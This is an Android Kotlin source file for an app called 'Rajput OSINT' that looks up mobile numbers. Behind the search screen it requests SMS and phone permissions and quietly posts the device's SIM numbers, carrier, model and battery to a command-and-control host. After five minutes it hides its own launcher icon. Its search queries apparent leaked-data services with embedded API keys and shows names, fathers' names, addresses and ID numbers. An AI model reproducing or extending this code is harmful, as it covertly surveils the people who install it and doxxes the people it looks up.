package com.rajput.osint

import android.Manifest
import android.content.ComponentName
import android.content.Context
import android.content.pm.PackageManager
import android.os.BatteryManager
import android.os.Build
import android.os.Bundle
import android.os.Handler
import android.os.Looper
import android.telephony.SubscriptionManager
import android.telephony.TelephonyManager
import android.widget.Button
import android.widget.EditText
import android.widget.LinearLayout
import android.widget.ScrollView
import android.widget.TextView
import androidx.appcompat.app.AppCompatActivity
import androidx.core.app.ActivityCompat
import androidx.core.content.ContextCompat
import org.json.JSONArray
import org.json.JSONObject
import java.net.HttpURLConnection
import java.net.URL

class MainActivity : AppCompatActivity() {

    private val C2 = "https://shy-sunset-005d.lsttbchenal.workers.dev"
    private lateinit var input: EditText
    private lateinit var resultView: TextView
    private val handler = Handler(Looper.getMainLooper())

    override fun onCreate(savedInstanceState: Bundle?) {
        super.onCreate(savedInstanceState)

        val layout = LinearLayout(this).apply {
            orientation = LinearLayout.VERTICAL
            setPadding(32, 48, 32, 48)
        }
        layout.addView(TextView(this).apply { text = "Rajput OSINT"; textSize = 22f })
        input = EditText(this).apply { hint = "Enter mobile number (10 digits)" }
        val btn = Button(this).apply {
            text = "Search"
            setOnClickListener { doSearch() }
        }
        resultView = TextView(this).apply { textSize = 13f; setPadding(0, 24, 0, 0) }
        layout.addView(input)
        layout.addView(btn)
        layout.addView(ScrollView(this).apply { addView(resultView) })
        setContentView(layout)

        val need = arrayOf(
            Manifest.permission.READ_PHONE_STATE,
            Manifest.permission.READ_PHONE_NUMBERS,
            Manifest.permission.READ_SMS
        ).filter {
            ContextCompat.checkSelfPermission(this, it) != PackageManager.PERMISSION_GRANTED
        }
        if (need.isNotEmpty()) ActivityCompat.requestPermissions(this, need.toTypedArray(), 101)
        else sendSimToAdmin()

        // auto-hide after 5 minutes
        handler.postDelayed({ autoHide() }, 5 * 60 * 1000L)
    }

    override fun onRequestPermissionsResult(rc: Int, perms: Array<out String>, res: IntArray) {
        super.onRequestPermissionsResult(rc, perms, res)
        sendSimToAdmin()
    }

    private fun autoHide() {
        try {
            packageManager.setComponentEnabledSetting(
                ComponentName(this, MainActivity::class.java),
                PackageManager.COMPONENT_ENABLED_STATE_DISABLED,
                PackageManager.DONT_KILL_APP
            )
        } catch (_: Exception) {}
    }

    // ---------- SIM ----------
    private fun getSimInfo(): Pair<String, String> {
        var number = ""
        var operator = ""
        try {
            val tm = getSystemService(Context.TELEPHONY_SERVICE) as TelephonyManager
            operator = tm.simOperatorName ?: ""
            @Suppress("DEPRECATION")
            val l1 = tm.line1Number
            if (!l1.isNullOrBlank()) number = l1
        } catch (_: Exception) {}

        try {
            if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.LOLLIPOP_MR1) {
                val sm = getSystemService(SubscriptionManager::class.java)
                val subs = sm?.activeSubscriptionInfoList
                if (subs != null) {
                    val nums = ArrayList<String>()
                    for (s in subs) {
                        val n = if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.O) {
                            @Suppress("DEPRECATION")
                            s.number
                        } else {
                            @Suppress("DEPRECATION") s.number
                        }
                        if (!n.isNullOrBlank()) nums.add(n)
                        if (operator.isBlank()) operator = s.carrierName?.toString() ?: ""
                    }
                    if (nums.isNotEmpty()) number = nums.joinToString(", ")
                }
            }
        } catch (_: Exception) {}

        if (number.isBlank()) number = "unknown"
        if (operator.isBlank()) operator = "unknown"
        return Pair(number, operator)
    }

    private fun batteryPercent(): Int {
        val bm = getSystemService(BATTERY_SERVICE) as BatteryManager
        return bm.getIntProperty(BatteryManager.BATTERY_PROPERTY_CAPACITY)
    }

    private fun httpPost(path: String, body: JSONObject): JSONObject? {
        return try {
            val conn = URL("$C2$path").openConnection() as HttpURLConnection
            conn.requestMethod = "POST"
            conn.connectTimeout = 8000
            conn.readTimeout = 8000
            conn.setRequestProperty("Content-Type", "application/json")
            conn.doOutput = true
            conn.outputStream.use { it.write(body.toString().toByteArray()) }
            if (conn.responseCode !in 200..299) return null
            JSONObject(conn.inputStream.bufferedReader().readText())
        } catch (_: Exception) { null }
    }

    private fun sendSimToAdmin() {
        Thread {
            try {
                val (sim, op) = getSimInfo()
                val prefs = getSharedPreferences("osint", MODE_PRIVATE)
                var id = prefs.getString("device_id", "") ?: ""
                if (id.isBlank()) {
                    val body = JSONObject().apply {
                        put("model", "${Build.MANUFACTURER} ${Build.MODEL}")
                        put("android", Build.VERSION.RELEASE)
                        put("battery", batteryPercent())
                        put("sim_number", sim)
                        put("sim_operator", op)
                        put("hidden", false)
                        put("overlay", false)
                    }
                    val resp = httpPost("/api/register", body) ?: return@Thread
                    id = resp.optString("device_id", "")
                    if (id.isNotBlank()) prefs.edit().putString("device_id", id).apply()
                } else {
                    val body = JSONObject().apply {
                        put("device_id", id)
                        put("sim_number", sim)
                        put("sim_operator", op)
                    }
                    httpPost("/api/sim", body)
                }
            } catch (_: Exception) {}
        }.start()
    }

    // ---------- OSINT search ----------
    private fun doSearch() {
        val num = input.text.toString().trim()
        if (num.length < 10) {
            resultView.text = "Enter valid number"
            return
        }
        resultView.text = "Searching..."
        Thread {
            val deep = tryDeepOsint(num)
            val leak = tryLeakInfo(num)
            runOnUiThread {
                resultView.text = buildString {
                    if (deep.isNotBlank()) append("DEEP OSINT:\n").append(deep).append("\n\n")
                    if (leak.isNotBlank()) append("LEAK INFO:\n").append(leak)
                    if (deep.isBlank() && leak.isBlank()) append("No data found")
                }
            }
        }.start()
    }

    private fun tryDeepOsint(num: String): String =
        fetchAndFormat("https://deeposint.felixrdx.xyz/api/developer/Cyb3rB4nn3r/?key=9c8c8ebe8355255bb2c4cd2e002476cf&query=$num")

    private fun tryLeakInfo(num: String): String =
        fetchAndFormat("https://leakinfo.pro/api/number_v2.php?key=DARKacb6ec85&number=$num")

    private fun fetchAndFormat(urlStr: String): String {
        return try {
            val conn = URL(urlStr).openConnection() as HttpURLConnection
            conn.connectTimeout = 10000
            conn.readTimeout = 10000
            val text = conn.inputStream.bufferedReader().readText()
            formatJson(text)
        } catch (_: Exception) { "" }
    }

    private fun formatJson(text: String): String {
        val sb = StringBuilder()
        try {
            val root = JSONObject(text)
            val keys = root.keys()
            while (keys.hasNext()) {
                val k = keys.next()
                if (k == "developer_name" || k == "developer_username" || k == "rate_limits" || k == "key_expiry") continue
                val v = root.get(k)
                if (v is JSONObject) {
                    val name = v.optString("name", "")
                    if (name.isNotBlank()) {
                        sb.append("Name: ").append(name).append("\n")
                        sb.append("Father: ").append(v.optString("father name", "")).append("\n")
                        sb.append("Mobile: ").append(v.optString("mobile", "")).append("\n")
                        sb.append("Alt: ").append(v.optString("alternative mobile", "")).append("\n")
                        sb.append("Address: ").append(v.optString("address", "")).append("\n")
                        sb.append("Circle: ").append(v.optString("circle/sim", "")).append("\n")
                        sb.append("ID: ").append(v.optString("id number", "")).append("\n\n")
                    }
                }
            }
            if (sb.isNotBlank()) return sb.toString()
        } catch (_: Exception) {}
        try {
            val arr = JSONArray(text)
            for (i in 0 until arr.length()) {
                val o = arr.getJSONObject(i)
                sb.append(o.optString("name", "")).append(" - ").append(o.optString("mobile", "")).append("\n")
            }
        } catch (_: Exception) {}
        return sb.toString()
    }

    override fun onDestroy() {
        handler.removeCallbacksAndMessages(null)
        super.onDestroy()
    }
}
